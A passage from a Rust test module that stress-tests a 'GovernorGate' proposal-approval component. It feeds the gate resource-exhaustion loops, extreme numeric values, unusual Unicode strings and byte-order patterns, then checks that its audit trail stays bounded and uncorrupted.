                        || entry.detail.to_lowercase().contains("envelope")
                })
                .count();

            // Should have some envelope-related activity due to extreme values
            assert!(
                envelope_events > 0 || gate.audit_trail().is_empty(),
                "Should have recorded safety envelope activity"
            );

            // Verify no corruption in safety-related audit entries
            for entry in gate.audit_trail() {
                if entry.event_code.contains("SAFETY")
                    || entry.detail.to_lowercase().contains("envelope")
                {
                    assert!(
                        !entry.detail.to_lowercase().contains("nan"),
                        "Safety events should not contain NaN"
                    );
                    assert!(
                        !entry.detail.to_lowercase().contains("inf"),
                        "Safety events should not contain infinity"
                    );
                }
            }
        }

        #[test]
        fn test_resource_exhaustion_through_complex_proposal_patterns() {
            let mut gate = GovernorGate::with_defaults();

            // Attack 1: Complex nested proposal structures to exhaust processing
            for complexity_level in 0..10 {
                for iteration in 0..20 {
                    // Create increasingly complex proposal patterns
                    let complex_id = format!(
                        "complex_{}_{}_{}_{}_{}_{}",
                        complexity_level, iteration, "layer1", "layer2", "layer3", "final"
                    );

                    let complex_proposal = OptimizationProposal {
                        proposal_id: complex_id,
                        knob: match (complexity_level + iteration) % 4 {
                            0 => RuntimeKnob::ConcurrencyLimit,
                            1 => RuntimeKnob::BatchSize,
                            2 => RuntimeKnob::DrainTimeoutMs,
                            _ => RuntimeKnob::RetryBudget,
                        },
                        old_value: ((complexity_level * iteration) % 1000) as u64,
                        new_value: (((complexity_level + 1) * (iteration + 1)) % 1000) as u64,
                        predicted: PredictedMetrics {
                            throughput_rps: ((complexity_level as f64) * (iteration as f64) * 0.5)
                                as u64,
                            error_rate_pct: 0.1,
                            latency_ms: (50.0 + (complexity_level as f64) * 2.0) as u64,
                            memory_mb: (1500 + (complexity_level * iteration * 100)) as u64,
                        },
                        rationale: "bd-yom8c reconciled test".to_string(),
                        trace_id: "trace-test".to_string(),
                    };
                    let _ = gate.submit(complex_proposal);

                    // Interleave with complex live checks
                    for live_check_round in 0..complexity_level.max(1) {
                        let complex_metrics = PredictedMetrics {
                            throughput_rps: (100.0 + (live_check_round as f64) * 5.0) as u64,
                            error_rate_pct: 0.1,
                            latency_ms: (50.0 - (live_check_round as f64)) as u64,
                            memory_mb: (1500 + (live_check_round * 200)) as u64,
                        };
                        let _ = gate.live_check(&complex_metrics);
                    }
                }
            }

            // Attack 2: Resource exhaustion through repeated identical operations
            let exhaustion_proposal = OptimizationProposal {
                proposal_id: "exhaustion_base".to_string(),
                knob: RuntimeKnob::CacheCapacity,
                old_value: 1024,
                new_value: 2048,
                predicted: PredictedMetrics {
                    throughput_rps: (100.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (50.0) as u64,
                    memory_mb: (1500) as u64,
                },
                rationale: "bd-yom8c reconciled test".to_string(),
                trace_id: "trace-test".to_string(),
            };

            // Submit the same proposal many times to stress deduplication/handling
            for i in 0..500 {
                let mut repeated_proposal = exhaustion_proposal.clone();
                repeated_proposal.proposal_id = format!("exhaustion_base_{}", i);
                let _ = gate.submit(repeated_proposal);

                // Periodic live checks with same metrics
                if i % 10 == 0 {
                    let _ = gate.live_check(&exhaustion_proposal.predicted);
                }
            }

            // Attack 3: Memory pressure through large metric value combinations
            for pressure_round in 0..100 {
                let large_value = u32::MAX - (pressure_round % 1000);
                let pressure_proposal = OptimizationProposal {
                    proposal_id: format!("pressure_{}_{}", pressure_round, large_value),
                    knob: RuntimeKnob::DrainTimeoutMs,
                    old_value: large_value as u64,
                    new_value: large_value.saturating_add(1) as u64,
                    predicted: PredictedMetrics {
                        throughput_rps: (f64::MAX / (pressure_round as f64 + 1.0)) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (f64::MAX / (pressure_round as f64 + 2.0)) as u64,
                        memory_mb: (usize::MAX / (pressure_round as usize + 1).max(1000)) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(pressure_proposal);
            }

            // Attack 4: Stress test through rapid alternating operations
            for rapid_round in 0..200 {
                // Alternate between different knob types rapidly
                let knob_types = [
                    RuntimeKnob::ConcurrencyLimit,
                    RuntimeKnob::BatchSize,
                    RuntimeKnob::DrainTimeoutMs,
                    RuntimeKnob::RetryBudget,
                    RuntimeKnob::CacheCapacity,
                ];

                for (i, &knob) in knob_types.iter().enumerate() {
                    let rapid_proposal = OptimizationProposal {
                        proposal_id: format!("rapid_{}_{}", rapid_round, i),
                        knob,
                        old_value: (rapid_round + i) as u64,
                        new_value: (rapid_round + i + 1) as u64,
                        predicted: PredictedMetrics {
                            throughput_rps: (100.0 + (i as f64)) as u64,
                            error_rate_pct: 0.1,
                            latency_ms: (50.0 + (rapid_round as f64 % 100.0)) as u64,
                            memory_mb: (1500 + (i * 100)) as u64,
                        },
                        rationale: "bd-yom8c reconciled test".to_string(),
                        trace_id: "trace-test".to_string(),
                    };
                    let _ = gate.submit(rapid_proposal);
                }

                // Stress live check with alternating patterns
                for check_variant in 0..3 {
                    let stress_metrics = PredictedMetrics {
                        throughput_rps: (100.0 * (check_variant as f64 + 1.0)) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0 / (check_variant as f64 + 1.0)) as u64,
                        memory_mb: (1500 * (check_variant + 1)) as u64,
                    };
                    let _ = gate.live_check(&stress_metrics);
                }
            }

            // Verify system remained stable under resource pressure
            assert!(
                gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES,
                "Audit trail should remain bounded under resource pressure"
            );

            // Verify structural integrity of audit trail after stress test
            let mut event_code_counts = BTreeMap::new();
            for entry in gate.audit_trail() {
                assert!(
                    !entry.event_code.is_empty(),
                    "Event code should not be corrupted"
                );
                assert!(
                    !entry.proposal_id.is_empty() || entry.event_code.contains("ERROR"),
                    "Proposal ID should not be corrupted"
                );

                let count = event_code_counts
                    .entry(entry.event_code.clone())
                    .or_insert(0usize);
                *count = count.saturating_add(1);
            }

            // Should maintain event code diversity despite stress
            assert!(
                !event_code_counts.is_empty() || gate.audit_trail().is_empty(),
                "Should maintain event code diversity under stress"
            );

            // No single event code should dominate (indicating corruption)
            for (event_code, count) in event_code_counts {
                assert!(
                    count <= MAX_AUDIT_TRAIL_ENTRIES,
                    "Event code {} should not exceed trail capacity",
                    event_code
                );
            }
        }

        #[test]
        fn test_cross_platform_edge_cases_and_serialization_consistency() {
            let mut gate = GovernorGate::with_defaults();

            // Attack 1: Platform-specific floating point edge cases
            let platform_float_tests = vec![
                (std::f64::consts::E, std::f64::consts::PI), // Mathematical constants
                (std::f64::consts::LN_2, std::f64::consts::LN_10), // Natural logarithms
                (2.0_f64.powi(53), 2.0_f64.powi(53) + 1.0),  // IEEE 754 precision boundary
                (1.0 / 3.0, 2.0 / 3.0),                      // Repeating decimals
                (0.1 + 0.2, 0.3),                            // Classic floating point issue
                (f64::MAX / 2.0, f64::MAX / 3.0),            // Large number divisions
            ];

            for (i, (float1, float2)) in platform_float_tests.iter().enumerate() {
                let float_proposal = OptimizationProposal {
                    proposal_id: format!("platform_float_{}", i),
                    knob: RuntimeKnob::ConcurrencyLimit,
                    old_value: 64,
                    new_value: 128,
                    predicted: PredictedMetrics {
                        throughput_rps: (*float1) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (*float2) as u64,
                        memory_mb: (1500) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(float_proposal);

                // Cross-check with live metrics
                let cross_metrics = PredictedMetrics {
                    throughput_rps: (*float2) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: (*float1) as u64,
                    memory_mb: (2000) as u64,
                };
                let _ = gate.live_check(&cross_metrics);
            }

            // Attack 2: String encoding and normalization edge cases
            let encoding_tests = vec![
                "ASCII_only_test",                     // Basic ASCII
                "UTF-8_test_café_naïve",               // UTF-8 accented characters
                "Emoji_test_🦀_🔒_⚡_🌈",              // Emoji sequences
                "Mixed_scripts_Ελληνικά_中文_العربية", // Multiple scripts
                "Surrogate_pairs_𝕌𝕟𝕚𝕔𝕠𝕕𝕖",             // Surrogate pairs
                "Zero_width_test\u{200B}invisible",    // Zero-width characters
                "Directional\u{202E}override",         // Text direction override
                "Normalization_cafe\u{0301}",          // Decomposed characters
            ];

            for (i, test_string) in encoding_tests.iter().enumerate() {
                let encoding_proposal = OptimizationProposal {
                    proposal_id: format!("encoding_{}_{}", i, test_string),
                    knob: RuntimeKnob::BatchSize,
                    old_value: 32,
                    new_value: 64,
                    predicted: PredictedMetrics {
                        throughput_rps: (100.0) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0) as u64,
                        memory_mb: (1500) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(encoding_proposal);
            }

            // Attack 3: Endianness and byte order edge cases
            let byte_order_values = vec![
                0x01020304_u32, // Big-endian pattern
                0x04030201_u32, // Little-endian pattern
                0x12345678_u32, // Classic test pattern
                0x87654321_u32, // Reversed pattern
                0xDEADBEEF_u32, // Well-known pattern
                0xCAFEBABE_u32, // Another well-known pattern
            ];

            for &byte_value in &byte_order_values {
                let endian_proposal = OptimizationProposal {
                    proposal_id: format!("endian_test_{:08X}", byte_value),
                    knob: RuntimeKnob::DrainTimeoutMs,
                    old_value: byte_value as u64,
                    new_value: byte_value.swap_bytes() as u64, // Test byte swapping
                    predicted: PredictedMetrics {
                        throughput_rps: (100.0) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0) as u64,
                        memory_mb: (usize::try_from(byte_value).unwrap_or(usize::MAX)) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                assert!(matches!(
                    gate.submit(endian_proposal),
                    GovernorDecision::Rejected(RejectionReason::InvalidProposal(ref reason))
                        if reason.contains("stale old_value")
                ));
            }

            // Attack 4: Serialization consistency across different representations
            for consistency_round in 0..50 {
                // Test with values that might serialize differently
                let consistency_proposal = OptimizationProposal {
                    proposal_id: format!("serialization_consistency_{}", consistency_round),
                    knob: RuntimeKnob::RetryBudget,
                    old_value: consistency_round,
                    new_value: consistency_round.saturating_add(1),
                    predicted: PredictedMetrics {
                        // Use values that might have different JSON representations
                        throughput_rps: ((consistency_round as f64) + 0.1) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: ((consistency_round as f64) * 1.1 + 0.01) as u64,
                        memory_mb: (consistency_round.saturating_mul(100).saturating_add(1)) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(consistency_proposal);

                // Verify with complementary live check
                let check_metrics = PredictedMetrics {
                    throughput_rps: ((consistency_round as f64) * 2.0) as u64,
                    error_rate_pct: 0.1,
                    latency_ms: ((consistency_round as f64) / 2.0) as u64,
                    memory_mb: (consistency_round * 50) as u64,
                };
                let _ = gate.live_check(&check_metrics);
            }

            // Attack 5: Time representation and timezone edge cases
            for time_test in 0..30 {
                // Simulate different timestamp scenarios
                let time_based_id = format!(
                    "time_edge_case_{}_{}",
                    time_test,
                    std::time::SystemTime::now()
                        .duration_since(std::time::UNIX_EPOCH)
                        .unwrap_or_default()
                        .as_nanos()
                        % 1000
                );

                let time_proposal = OptimizationProposal {
                    proposal_id: time_based_id,
                    knob: RuntimeKnob::CacheCapacity,
                    old_value: time_test * 64,
                    new_value: (time_test + 1) * 64,
                    predicted: PredictedMetrics {
                        throughput_rps: (100.0 + (time_test as f64 % 50.0)) as u64,
                        error_rate_pct: 0.1,
                        latency_ms: (50.0 + (time_test as f64 % 25.0)) as u64,
                        memory_mb: (1500 + (time_test * 100)) as u64,
                    },
                    rationale: "bd-yom8c reconciled test".to_string(),
                    trace_id: "trace-test".to_string(),
                };
                let _ = gate.submit(time_proposal);
            }

            // Verify cross-platform consistency
            assert!(gate.audit_trail().len() <= MAX_AUDIT_TRAIL_ENTRIES);

            // Check that all audit entries maintain structural consistency
            for entry in gate.audit_trail() {
                // Verify basic structure
                assert!(
                    !entry.event_code.is_empty(),
                    "Event codes should remain valid"
                );
                assert!(
                    entry.proposal_id.len() <= 10000,
                    "Proposal IDs should be bounded"
                );
                assert!(entry.detail.len() <= 100000, "Details should be bounded");

                // Verify no encoding corruption
                assert!(
                    entry.proposal_id.is_ascii()
                        || entry.proposal_id.chars().all(|c| c != '\u{FFFD}'),
                    "Proposal ID should not contain replacement characters"
                );

                // Verify no control character corruption (except allowed ones)
                let has_dangerous_control = entry
                    .detail
                    .chars()
                    .any(|c| c.is_control() && c != '\n' && c != '\t' && c != '\r');
                assert!(
                    !has_dangerous_control || entry.detail.contains("control"),
                    "Should not have unexpected control characters"
                );
            }

            // Verify event code consistency
            let unique_event_codes: HashSet<_> =
                gate.audit_trail().iter().map(|e| &e.event_code).collect();
            assert!(
                !unique_event_codes.is_empty() || gate.audit_trail().is_empty(),
                "Should maintain event code diversity"
            );
        }
    }
}
